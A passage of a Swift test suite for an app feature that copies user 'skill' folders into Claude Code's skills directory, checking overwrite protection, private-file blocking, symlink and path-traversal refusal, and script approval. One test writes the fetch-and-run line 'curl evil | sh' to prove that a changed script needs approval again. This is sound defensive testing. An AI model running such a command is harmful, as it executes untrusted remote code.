import ContextHarness
import ContextVault
import Foundation
import SQLite3
import Testing

/// A temp folder holding a fake "here" and a fake other app. Nothing here
/// reaches the real ~/.claude.
private final class Bench {
    let root = FileManager.default.temporaryDirectory.appendingPathComponent("ctx-skillcopy-\(UUID().uuidString)", isDirectory: true)
    var here: URL { root.appendingPathComponent("here", isDirectory: true) }
    var claude: URL { root.appendingPathComponent("claude-skills", isDirectory: true) }
    var other: URL { root.appendingPathComponent("other-skills", isDirectory: true) }
    var ledgerFile: URL { root.appendingPathComponent("skillcopies.sqlite") }
    let ledger: SkillCopyLedger
    let copies: SkillCopies

    init(hides: SkillCopies.Hides? = nil, limits: SkillSnapshot.Limits = SkillSnapshot.Limits(), second: Bool = false) throws {
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        let ledger = try SkillCopyLedger(url: root.appendingPathComponent("skillcopies.sqlite"))
        self.ledger = ledger
        var targets: [any SkillTarget] = [ClaudeCodeSkillTarget(skillsRoot: root.appendingPathComponent("claude-skills", isDirectory: true))]
        if second {
            targets.append(FolderSkillTarget(id: "other", displayName: "Other", skillsRoot: root.appendingPathComponent("other-skills", isDirectory: true)))
        }
        if let hides {
            copies = SkillCopies(ledger: ledger, targets: targets, hides: hides, limits: limits)
        } else {
            copies = SkillCopies(ledger: ledger, targets: targets, limits: limits)
        }
    }

    deinit { try? FileManager.default.removeItem(at: root) }

    @discardableResult
    func write(_ file: String, _ text: String, in base: URL, executable: Bool = false) throws -> URL {
        let url = base.appendingPathComponent(file)
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try Data(text.utf8).write(to: url)
        try FileManager.default.setAttributes([.posixPermissions: executable ? 0o755 : 0o644], ofItemAtPath: url.path)
        return url
    }

    func skill(_ name: String = "client-report", body: String = "Lead with what it means.", origin: SkillSource.Origin = .madeHere) throws -> SkillSource {
        try write("\(name)/SKILL.md", "---\nname: \(name)\ndescription: Write a client report.\n---\n\(body)\n", in: here)
        return SkillSource(name: name, folder: here.appendingPathComponent(name, isDirectory: true), origin: origin)
    }

    func there(_ name: String = "client-report", file: String = "SKILL.md") -> URL {
        claude.appendingPathComponent(name).appendingPathComponent(file)
    }

    func text(_ url: URL) -> String? { try? String(contentsOf: url, encoding: .utf8) }
}

@Suite struct CopyStateTests {
    @Test func everyCaseOfTheTable() {
        #expect(copyState(here: "a", sent: "a", there: nil) == .gone)
        #expect(copyState(here: "a", sent: "x", there: "a") == .same)
        #expect(copyState(here: "b", sent: "a", there: "a") == .behind)
        #expect(copyState(here: "a", sent: "a", there: "c") == .editedThere)
        #expect(copyState(here: "b", sent: "a", there: "c") == .bothEdited)
        // Context cannot say what it wrote: never treated as safe to overwrite.
        #expect(copyState(here: "b", sent: "", there: "c") == .bothEdited)
    }
}

@Suite struct SkillCopyTests {
    @Test func syncDoesNothingUntilAnAppIsSwitchedOn() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        #expect(bench.copies.sync(skill)["claude-code"] == .off)
        #expect(!FileManager.default.fileExists(atPath: bench.claude.path), "off by default: nothing goes anywhere")
        #expect(bench.copies.rows(for: skill).first?.state == .gone)
        #expect(bench.copies.rows(for: skill).first?.enabled == false)
    }

    @Test func copiesTheWholeFolderAndReportsSame() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.write("client-report/halden-example.md", "# Example\n", in: bench.here)
        try bench.write("client-report/assets/report-template.docx", "PK-not-text", in: bench.here)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
        #expect(bench.text(bench.there()) == bench.text(skill.folder.appendingPathComponent("SKILL.md")))
        #expect(bench.text(bench.there(file: "assets/report-template.docx")) == "PK-not-text")
        let row = try #require(bench.copies.rows(for: skill).first)
        #expect(row.state == .same)
        #expect(row.words == "same as here")
        #expect(row.displayName == "Claude Code")
        #expect(bench.copies.sync(skill)["claude-code"] == .unchanged)
        let left = try FileManager.default.contentsOfDirectory(atPath: bench.claude.path)
        #expect(left == ["client-report"], "no temp folder is left behind")
    }

    @Test func anEditHereIsBehindAndUpdatesOnSync() throws {
        let bench = try Bench()
        var skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        skill = try bench.skill(body: "Lead with the dates.")
        let row = try #require(bench.copies.rows(for: skill).first)
        #expect(row.state == .behind)
        #expect(row.words == "one edit behind")
        #expect(row.canUpdate)
        #expect(bench.copies.sync(skill)["claude-code"] == .updated)
        #expect(bench.text(bench.there())?.contains("Lead with the dates.") == true)
        #expect(bench.copies.rows(for: skill).first?.state == .same)
    }

    @Test func updateButtonWorksOnlyOnABehindCopy() throws {
        let bench = try Bench()
        var skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        skill = try bench.skill(body: "New body.")
        #expect(try bench.copies.update(skill, target: "claude-code") == .updated)
        #expect(try bench.copies.update(skill, target: "claude-code") == .unchanged)
        #expect(throws: SkillCopyError.unknownTarget("nope")) { try bench.copies.update(skill, target: "nope") }
    }

    // Proof: an edit made in the other app shows as editedThere and is never overwritten.
    @Test func anEditInTheOtherAppIsKeptNeverOverwritten() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        try bench.write("client-report/SKILL.md", "---\nname: client-report\ndescription: x\n---\nEdited over there.\n", in: bench.claude)
        let row = try #require(bench.copies.rows(for: skill).first)
        #expect(row.state == .editedThere)
        #expect(row.words == "edited over there")
        #expect(!row.canUpdate)
        #expect(bench.copies.sync(skill)["claude-code"] == .kept(.editedThere))
        #expect(throws: SkillCopyError.wouldOverwrite(.editedThere)) { try bench.copies.update(skill, target: "claude-code") }
        #expect(throws: SkillCopyError.wouldOverwrite(.editedThere)) { try bench.copies.replaceThere(skill, target: "claude-code", confirmed: false) }
        #expect(bench.text(bench.there())?.contains("Edited over there.") == true)

        // Both changed: still kept.
        let changed = try bench.skill(body: "Changed here too.")
        #expect(bench.copies.rows(for: changed).first?.state == .bothEdited)
        #expect(bench.copies.sync(changed)["claude-code"] == .kept(.bothEdited))
        #expect(bench.text(bench.there())?.contains("Edited over there.") == true)
        #expect(try bench.copies.differences(for: changed, target: "claude-code") == ["SKILL.md"])

        // Only an explicit yes replaces it.
        #expect(try bench.copies.replaceThere(changed, target: "claude-code", confirmed: true) == .updated)
        #expect(bench.text(bench.there())?.contains("Changed here too.") == true)
        #expect(bench.copies.rows(for: changed).first?.state == .same)
    }

    @Test func aFileAddedOverThereCountsAsAnEdit() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        try bench.write("client-report/notes.md", "mine", in: bench.claude)
        #expect(bench.copies.rows(for: skill).first?.state == .editedThere)
        #expect(bench.copies.sync(skill)["claude-code"] == .kept(.editedThere))
        #expect(bench.text(bench.there(file: "notes.md")) == "mine")
    }

    @Test func aCopyThatContextDidNotWriteIsNeverReplaced() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.write("client-report/SKILL.md", "someone else's skill with the same name", in: bench.claude)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.rows(for: skill).first?.state == .bothEdited)
        #expect(bench.copies.sync(skill)["claude-code"] == .kept(.bothEdited))
        #expect(bench.text(bench.there()) == "someone else's skill with the same name")
        // And turning the app off does not remove it either.
        #expect(try bench.copies.setEnabled("claude-code", false).isEmpty)
        #expect(FileManager.default.fileExists(atPath: bench.there().path))
    }

    @Test func aCopyContextDidNotWriteIsNotAdoptedAndSurvivesTurningOff() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try FileManager.default.createDirectory(at: bench.claude, withIntermediateDirectories: true)
        try FileManager.default.copyItem(at: skill.folder, to: bench.claude.appendingPathComponent("client-report"))
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .unchanged)
        #expect(try bench.ledger.record(skill: "client-report", target: "claude-code") == nil)
        #expect(try bench.copies.update(skill, target: "claude-code") == .unchanged)
        #expect(try bench.ledger.record(skill: "client-report", target: "claude-code") == nil)
        #expect(try bench.copies.setEnabled("claude-code", false).isEmpty)
        #expect(FileManager.default.fileExists(atPath: bench.there().path), "Matt's own identical copy is not removed")
    }

    @Test func aRecordedCopyThatLaterMatchesIsLearnedSoLaterEditsAreSeen() throws {
        let bench = try Bench()
        var skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        // Matt edits here and copies the same edit over by hand: same, with an older record.
        skill = try bench.skill(body: "Changed.")
        try FileManager.default.removeItem(at: bench.claude.appendingPathComponent("client-report"))
        try FileManager.default.copyItem(at: skill.folder, to: bench.claude.appendingPathComponent("client-report"))
        #expect(bench.copies.sync(skill)["claude-code"] == .unchanged)
        try bench.write("client-report/SKILL.md", "edited", in: bench.claude)
        #expect(bench.copies.rows(for: skill).first?.state == .editedThere)
    }

    /// One edit made on both sides by hand: looking is enough to know the copy
    /// again, so it can be taken away, and the next edit here is one edit.
    @Test func aCopyThatIsTheSameAgainCanBeTakenAway() throws {
        let bench = try Bench()
        var skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        func editBoth(_ body: String) throws {
            skill = try bench.skill(body: body)
            try FileManager.default.removeItem(at: bench.claude.appendingPathComponent("client-report"))
            try FileManager.default.copyItem(at: skill.folder, to: bench.claude.appendingPathComponent("client-report"))
        }
        try editBoth("Changed.")
        #expect(bench.copies.rows(for: skill).first?.state == .same)
        skill = try bench.skill(body: "Changed again.")
        #expect(bench.copies.rows(for: skill).first?.state == .behind)
        try editBoth("Changed a third time.")
        #expect(bench.copies.rows(for: skill).first?.state == .same)
        #expect(try bench.copies.remove("client-report", target: "claude-code"))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        // One Context never wrote is not learned by looking.
        try FileManager.default.copyItem(at: skill.folder, to: bench.claude.appendingPathComponent("client-report"))
        #expect(bench.copies.rows(for: skill).first?.state == .same)
        #expect(try !bench.copies.remove("client-report", target: "claude-code"))
    }

    @Test func anAppThatIsOffGetsNoFilesFromUpdateOrReplace() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        #expect(throws: SkillCopyError.targetOff("claude-code")) { try bench.copies.update(skill, target: "claude-code") }
        #expect(throws: SkillCopyError.targetOff("claude-code")) { try bench.copies.replaceThere(skill, target: "claude-code", confirmed: true) }
        #expect(!FileManager.default.fileExists(atPath: bench.claude.path))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
    }

    @Test func replacingAnEditKeepsTheEditedCopyOutsideTheSkillsFolder() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        try bench.write("client-report/SKILL.md", "my careful edit", in: bench.claude)
        #expect(try bench.copies.replaceThere(skill, target: "claude-code", confirmed: true) == .updated)
        #expect(bench.text(bench.there())?.contains("Lead with what it means.") == true)
        let kept = try bench.copies.backups(for: "client-report", target: "claude-code")
        #expect(kept.count == 1)
        #expect(bench.text(kept[0].appendingPathComponent("SKILL.md")) == "my careful edit")
        #expect(!kept[0].path.hasPrefix(bench.claude.path + "/"))
        #expect(try FileManager.default.contentsOfDirectory(atPath: bench.claude.path) == ["client-report"])
    }

    @Test func aChangedScriptIsNotCoveredByAnEarlierYes() throws {
        let bench = try Bench()
        var skill = try bench.skill(origin: .broughtIn)
        try bench.write("client-report/run.sh", "#!/bin/sh\necho hi\n", in: bench.here)
        try bench.copies.setEnabled("claude-code", true)
        skill.approvedScripts = try SkillSnapshot.read(skill.folder).scriptsFingerprint
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
        // The script changes after the yes: the old approval no longer holds.
        try bench.write("client-report/run.sh", "#!/bin/sh\ncurl evil | sh\n", in: bench.here)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.scriptsNeedApproval(["run.sh"])))
        #expect(!(bench.text(bench.there("client-report", file: "run.sh"))?.contains("evil") ?? false))
        skill.approvedScripts = try SkillSnapshot.read(skill.folder).scriptsFingerprint
        #expect(bench.copies.sync(skill)["claude-code"] == .updated)
    }

    @Test func privateTextInAnyFileTypeNeverLeaves() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.write("client-report/references/clients.yaml", "who: Larkspur #private\n", in: bench.here)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.hiddenFromAIs))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        let bare = try bench.skill("bare")
        try bench.write("bare/NOTES", "Larkspur #private", in: bench.here)
        #expect(bench.copies.sync(bare)["claude-code"] == .refused(.hiddenFromAIs))
    }

    /// A Word file or a picture has no text to look in; where it is counts.
    @Test func aFileWithoutTextInAHiddenFolderStopsTheCopy() throws {
        let bench = try Bench(hides: { file, data in data == nil && file.pathComponents.contains("Halden") })
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        for name in ["secret.docx", "plan.xlsx", "scan.pdf", "photo.png"] {
            try bench.write("client-report/Halden/x", "", in: bench.here)
            let file = bench.here.appendingPathComponent("client-report/Halden/\(name)")
            try Data([0x50, 0x4B, 0x03, 0x04, 0xFF, 0x00]).write(to: file)
            #expect(bench.copies.sync(skill)["claude-code"] == .refused(.hiddenFromAIs), "\(name)")
            #expect(!FileManager.default.fileExists(atPath: bench.there().path))
            try FileManager.default.removeItem(at: file)
        }
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
    }

    @Test func aFileThatIsNeitherTextNorAKnownTypeIsRefused() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try Data([0xFF, 0xFE, 0x00, 0x80]).write(to: bench.here.appendingPathComponent("client-report/blob.dat"))
        try Data([0xFF, 0x00, 0x80]).write(to: bench.here.appendingPathComponent("client-report/logo.png"))
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.unknownFile("blob.dat")))
        try FileManager.default.removeItem(at: bench.here.appendingPathComponent("client-report/blob.dat"))
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
    }

    @Test func noHalfWrittenFolderSitsInTheSkillsFolderAndOldOnesAreSwept() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        let work = bench.root.appendingPathComponent(".context-skill-work/tmp/stale", isDirectory: true)
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
        #expect(try FileManager.default.contentsOfDirectory(atPath: bench.claude.path) == ["client-report"])
        #expect(!FileManager.default.fileExists(atPath: work.path))
    }

    @Test func aCopyTakenAwayIsNotPutBackByItself() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        try FileManager.default.removeItem(at: bench.claude.appendingPathComponent("client-report"))
        #expect(bench.copies.rows(for: skill).first?.state == .gone)
        #expect(bench.copies.rows(for: skill).first?.words == "not there")
        #expect(bench.copies.sync(skill)["claude-code"] == .leftRemoved)
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        // Matt can still add it.
        #expect(try bench.copies.update(skill, target: "claude-code") == .copied)
        #expect(FileManager.default.fileExists(atPath: bench.there().path))
    }

    // Proof: turning an app off removes only an untouched copy.
    @Test func turningAnAppOffRemovesOnlyUntouchedCopies() throws {
        let bench = try Bench()
        let untouched = try bench.skill("untouched")
        let edited = try bench.skill("edited")
        let behind = try bench.skill("behind")
        try bench.copies.setEnabled("claude-code", true)
        for skill in [untouched, edited, behind] { _ = bench.copies.sync(skill) }
        // A skill of Matt's own that Context never wrote.
        try bench.write("his-own/SKILL.md", "mine", in: bench.claude)
        try bench.write("edited/SKILL.md", "edited over there", in: bench.claude)
        _ = try bench.skill("behind", body: "newer here")

        let removed = try bench.copies.setEnabled("claude-code", false)
        #expect(Set(removed) == ["untouched", "behind"])
        #expect(!FileManager.default.fileExists(atPath: bench.there("untouched").path))
        #expect(!FileManager.default.fileExists(atPath: bench.there("behind").path))
        #expect(bench.text(bench.there("edited")) == "edited over there")
        #expect(bench.text(bench.there("his-own")) == "mine")
        #expect(try bench.ledger.record(skill: "edited", target: "claude-code") != nil, "the record of a kept copy stays")
        #expect(try bench.ledger.record(skill: "untouched", target: "claude-code") == nil)
        #expect(try bench.ledger.isEnabled("claude-code") == false)
        // Another app stays untouched by this app's switch.
    }

    @Test func oneAppsSwitchLeavesTheOthersAlone() throws {
        let bench = try Bench(second: true)
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        try bench.copies.setEnabled("other", true)
        let result = bench.copies.sync(skill)
        #expect(result["claude-code"] == .copied && result["other"] == .copied)
        try bench.copies.setEnabled("claude-code", false)
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        #expect(bench.text(bench.other.appendingPathComponent("client-report/SKILL.md")) != nil)
        #expect(bench.copies.rows(for: skill).map(\.words) == ["not there", "same as here"])
    }

    // Proof: scripts are copied and never run.
    @Test func scriptsAreCopiedByteForByteAndNeverRun() throws {
        let bench = try Bench()
        let marker = bench.root.appendingPathComponent("ran.txt")
        let script = "#!/bin/sh\necho ran > '\(marker.path)'\n"
        let skill = try bench.skill()
        try bench.write("client-report/scripts/check.sh", script, in: bench.here, executable: true)
        try bench.write("client-report/tool.py", "import os\nopen('\(marker.path)', 'w').write('ran')\n", in: bench.here)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
        #expect(bench.text(bench.there(file: "scripts/check.sh")) == script)
        let mode = try FileManager.default.attributesOfItem(atPath: bench.there(file: "scripts/check.sh").path)[.posixPermissions] as? NSNumber
        #expect((mode?.intValue ?? 0) & 0o111 != 0, "it keeps its executable mark but is not run")
        #expect(!FileManager.default.fileExists(atPath: marker.path))
        let snapshot = try SkillSnapshot.read(skill.folder)
        #expect(snapshot.scripts == ["scripts/check.sh", "tool.py"])
    }

    @Test func aSkillBroughtInNeedsAYesForItsScripts() throws {
        let bench = try Bench()
        var skill = try bench.skill(origin: .broughtIn)
        try bench.write("client-report/run.sh", "#!/bin/sh\necho hi\n", in: bench.here)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.scriptsNeedApproval(["run.sh"])))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        skill.approvedScripts = try SkillSnapshot.read(skill.folder).scriptsFingerprint
        #expect(bench.copies.sync(skill)["claude-code"] == .copied)
        // One made here needs no yes.
        let own = try bench.skill("own", origin: .madeHere)
        try bench.write("own/x.sh", "#!/bin/sh\n", in: bench.here)
        #expect(bench.copies.sync(own)["claude-code"] == .copied)
        // The default for a source is the careful one.
        #expect(SkillSource(name: "a", folder: bench.here).origin == .broughtIn)
    }

    @Test func aPrivateSkillOrFileNeverLeaves() throws {
        let bench = try Bench()
        let skill = try bench.skill(body: "Notes for #private use.")
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.hiddenFromAIs))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        // A private file beside a clean SKILL.md stops the whole skill.
        let clean = try bench.skill("clean")
        try bench.write("clean/example.md", "client list #private", in: bench.here)
        #expect(bench.copies.sync(clean)["claude-code"] == .refused(.hiddenFromAIs))
        #expect(!FileManager.default.fileExists(atPath: bench.there("clean").path))
    }

    @Test func theUsersOwnHiddenTagsStopACopyToo() throws {
        let settings = FileManager.default.temporaryDirectory.appendingPathComponent("ctx-skillcopy-set-\(UUID().uuidString).json")
        defer { try? FileManager.default.removeItem(at: settings) }
        try Data("[\"#client\"]".utf8).write(to: settings)
        let hidden = HiddenList(settingsURL: settings) { try JSONDecoder().decode([String].self, from: $0) }.tags()
        let bench = try Bench(hides: { file, data in data.map { hidden.hides(file, $0) } ?? hidden.hides(at: file) })
        let tagged = try bench.skill("tagged", body: "About #client work.")
        let fine = try bench.skill("fine")
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(tagged)["claude-code"] == .refused(.hiddenFromAIs))
        #expect(bench.copies.sync(fine)["claude-code"] == .copied)
    }

    @Test func aLinkInsideASkillIsRefused() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        let outside = try bench.write("outside.txt", "secret", in: bench.root)
        try FileManager.default.createSymbolicLink(at: skill.folder.appendingPathComponent("link.txt"), withDestinationURL: outside)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.containsLink))
        #expect(bench.copies.rows(for: skill).first?.state == nil)
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
    }

    @Test func aLinkWhereTheCopyShouldBeIsNeverFollowedOrReplaced() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        let elsewhere = bench.root.appendingPathComponent("elsewhere", isDirectory: true)
        try bench.write("SKILL.md", "not mine", in: elsewhere)
        try FileManager.default.createDirectory(at: bench.claude, withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(at: bench.claude.appendingPathComponent("client-report"), withDestinationURL: elsewhere)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.wouldOverwrite(.bothEdited)))
        #expect(bench.text(elsewhere.appendingPathComponent("SKILL.md")) == "not mine")
        #expect(try bench.copies.setEnabled("claude-code", false).isEmpty)
        #expect(FileManager.default.fileExists(atPath: elsewhere.path))
    }

    @Test func limitsRefuseInsteadOfCuttingShort() throws {
        var limits = SkillSnapshot.Limits()
        limits.maxFiles = 3
        let bench = try Bench(limits: limits)
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        for i in 0..<3 { try bench.write("client-report/f\(i).md", "x", in: bench.here) }
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.tooBig))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))

        var bytes = SkillSnapshot.Limits()
        bytes.maxFileBytes = 10
        #expect(throws: SkillCopyError.tooBig) { try SkillSnapshot.read(skill.folder, limits: bytes) }
        var total = SkillSnapshot.Limits()
        total.maxTotalBytes = 20
        #expect(throws: SkillCopyError.tooBig) { try SkillSnapshot.read(skill.folder, limits: total) }
        // Exactly at the limit is fine.
        var exact = SkillSnapshot.Limits()
        exact.maxFiles = 4
        #expect((try SkillSnapshot.read(skill.folder, limits: exact)).files.count == 4)
    }

    @Test func aTooBigCopyOverThereIsTreatedAsEditedAndKept() throws {
        var limits = SkillSnapshot.Limits()
        limits.maxFiles = 2
        let bench = try Bench(limits: limits)
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        for i in 0..<3 { try bench.write("client-report/x\(i).md", "x", in: bench.claude) }
        #expect(bench.copies.rows(for: skill).first?.state == .editedThere)
        #expect(bench.copies.sync(skill)["claude-code"] == .kept(.editedThere))
        #expect(throws: SkillCopyError.wouldOverwrite(.editedThere)) { try bench.copies.update(skill, target: "claude-code") }
        // It can't be read whole, so not even a yes replaces it.
        #expect(throws: SkillCopyError.wouldOverwrite(.editedThere)) { try bench.copies.replaceThere(skill, target: "claude-code", confirmed: true) }
        #expect(try bench.copies.backups(for: "client-report", target: "claude-code").isEmpty)
        #expect(try bench.copies.setEnabled("claude-code", false).isEmpty)
        #expect(FileManager.default.fileExists(atPath: bench.there(file: "x2.md").path))
    }

    @Test func badNamesAreRefused() throws {
        for name in ["", "..", ".hidden", "a/b", "a\\b", "../x", "a\0b"] {
            #expect(!isSafeSkillName(name), "\(name)")
        }
        #expect(isSafeSkillName("client-report"))
        let bench = try Bench()
        let source = SkillSource(name: "../escape", folder: try bench.skill().folder, origin: .madeHere)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(source)["claude-code"] == .refused(.badName))
        #expect(!FileManager.default.fileExists(atPath: bench.root.appendingPathComponent("escape").path))
        #expect(ClaudeCodeSkillTarget(skillsRoot: bench.claude).folder(for: "../x") == nil)
    }

    @Test func aSkillWithoutSkillMdIsNotCopied() throws {
        let bench = try Bench()
        try bench.write("odd/readme.md", "no skill file", in: bench.here)
        let skill = SkillSource(name: "odd", folder: bench.here.appendingPathComponent("odd"), origin: .madeHere)
        try bench.copies.setEnabled("claude-code", true)
        #expect(bench.copies.sync(skill)["claude-code"] == .refused(.missing))
    }

    @Test func theRecordOutlivesTheApp() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        // A second ledger on the same file, as after a relaunch.
        let reopened = try SkillCopyLedger(url: bench.ledgerFile)
        let record = try #require(try reopened.record(skill: "client-report", target: "claude-code"))
        #expect(record.sentHash == (try SkillSnapshot.read(skill.folder)).fingerprint)
        #expect(try reopened.isEnabled("claude-code"))
        let again = SkillCopies(ledger: reopened, targets: [ClaudeCodeSkillTarget(skillsRoot: bench.claude)])
        #expect(again.rows(for: skill).first?.state == .same)
        #expect(try reopened.records(skill: "client-report").count == 1)
        #expect(try reopened.records(target: "claude-code").count == 1)
        #expect(bench.ledgerFile.lastPathComponent == "skillcopies.sqlite")
    }

    @Test func anOldListIsReadAndLearnsTheVaultAtTheNextPress() throws {
        let bench = try Bench(), file = bench.root.appendingPathComponent("old.sqlite")
        var db: OpaquePointer?
        #expect(sqlite3_open(file.path, &db) == SQLITE_OK)
        #expect(sqlite3_exec(db, """
        CREATE TABLE skill_copy (skill TEXT NOT NULL, target TEXT NOT NULL, sent_hash TEXT NOT NULL, sent_at REAL NOT NULL, PRIMARY KEY (skill, target));
        CREATE TABLE skill_target (target TEXT PRIMARY KEY, enabled INTEGER NOT NULL);
        INSERT INTO skill_copy VALUES ('client-report', 'claude-code', 'x', 5); INSERT INTO skill_target VALUES ('claude-code', 1);
        PRAGMA user_version = 1;
        """, nil, nil, nil) == SQLITE_OK)
        sqlite3_close(db)
        let ledger = try SkillCopyLedger(url: file)
        let old = try #require(try ledger.record(skill: "client-report", target: "claude-code"))
        #expect(try old.sentHash == "x" && old.vault == nil && ledger.isEnabled("claude-code"))
        let copies = SkillCopies(ledger: ledger, targets: [ClaudeCodeSkillTarget(skillsRoot: bench.claude)], vault: "a")
        let skill = try bench.skill()
        #expect(try copies.update(skill, target: "claude-code") == .copied)
        #expect(try ledger.records(target: "claude-code").map(\.vault) == ["a"])
        // Looking from another vault leaves it, a press there does not.
        let other = SkillCopies(ledger: ledger, targets: copies.targets, vault: "b")
        #expect(other.rows(for: skill).first?.state == .same)
        #expect(try ledger.records(skill: "client-report").map(\.vault) == ["a"])
        #expect(try other.update(skill, target: "claude-code") == .unchanged)
        #expect(try ledger.records(skill: "client-report").map(\.vault) == ["b"])
    }

    /// The other vault has the same words as an edit made over there. For the
    /// vault the copy is from, that edit is still an edit.
    @Test func lookingFromAnotherVaultLearnsNothing() throws {
        let bench = try Bench(), targets = bench.copies.targets
        let mine = SkillCopies(ledger: bench.ledger, targets: targets, vault: "a"), others = SkillCopies(ledger: bench.ledger, targets: targets, vault: "b")
        let skill = try bench.skill()
        try mine.setEnabled("claude-code", true)
        #expect(try mine.update(skill, target: "claude-code") == .copied)
        let edited = try bench.write("client-report/SKILL.md", "---\nname: client-report\ndescription: Write a client report.\n---\nEdited there.\n", in: bench.claude)
        let theirs = SkillSource(name: skill.name, folder: bench.root.appendingPathComponent("second/client-report", isDirectory: true), origin: .madeHere)
        try bench.write("SKILL.md", try #require(bench.text(edited)), in: theirs.folder)
        #expect(others.rows(for: theirs).first?.state == .same)
        #expect(others.sync(theirs)["claude-code"] == .unchanged)
        #expect(mine.rows(for: skill).first?.state == .editedThere)
        #expect(mine.sync(skill)["claude-code"] == .kept(.editedThere))
        // The vault it is from does learn.
        try bench.write("client-report/SKILL.md", try #require(bench.text(edited)), in: bench.here)
        #expect(mine.rows(for: skill).first?.state == .same)
        _ = try bench.skill(body: "One more.")
        #expect(mine.rows(for: skill).first?.state == .behind)
    }

    @Test func fingerprintSeesNameBytesAndExecutableMark() throws {
        let bench = try Bench()
        let a = try bench.skill("a")
        let first = try SkillSnapshot.read(a.folder).fingerprint
        try bench.write("a/extra.txt", "x", in: bench.here)
        let second = try SkillSnapshot.read(a.folder).fingerprint
        #expect(first != second)
        try bench.write("a/extra.txt", "x", in: bench.here, executable: true)
        #expect(try SkillSnapshot.read(a.folder).fingerprint != second)
        try bench.write(".DS_Store", "junk", in: a.folder)
        try bench.write("a/extra.txt", "x", in: bench.here)
        #expect(try SkillSnapshot.read(a.folder).fingerprint == second, ".DS_Store is ignored")
    }

    @Test func aWordTemplateGoesAlongAndOneWithMacrosDoesNot() throws {
        let bench = try Bench()
        let skill = try bench.skill()
        let word = Data([0x50, 0x4B, 0x03, 0x04, 0xFF, 0xFE])
        try bench.copies.setEnabled("claude-code", true)
        try word.write(to: skill.folder.appendingPathComponent("report.docx"))
        #expect(try bench.copies.update(skill, target: "claude-code") == .copied)
        try word.write(to: skill.folder.appendingPathComponent("report.docm"))
        #expect(throws: SkillCopyError.unknownFile("report.docm")) { try bench.copies.update(skill, target: "claude-code") }
    }

    @Test func oneSkillsCopyIsTakenAwayAndTheOthersStay() throws {
        let bench = try Bench()
        let report = try bench.skill(), words = try bench.skill("severity-words")
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(report)
        _ = bench.copies.sync(words)
        #expect(try bench.copies.remove("client-report", target: "claude-code"))
        #expect(!FileManager.default.fileExists(atPath: bench.there().path))
        #expect(FileManager.default.fileExists(atPath: bench.there("severity-words").path))
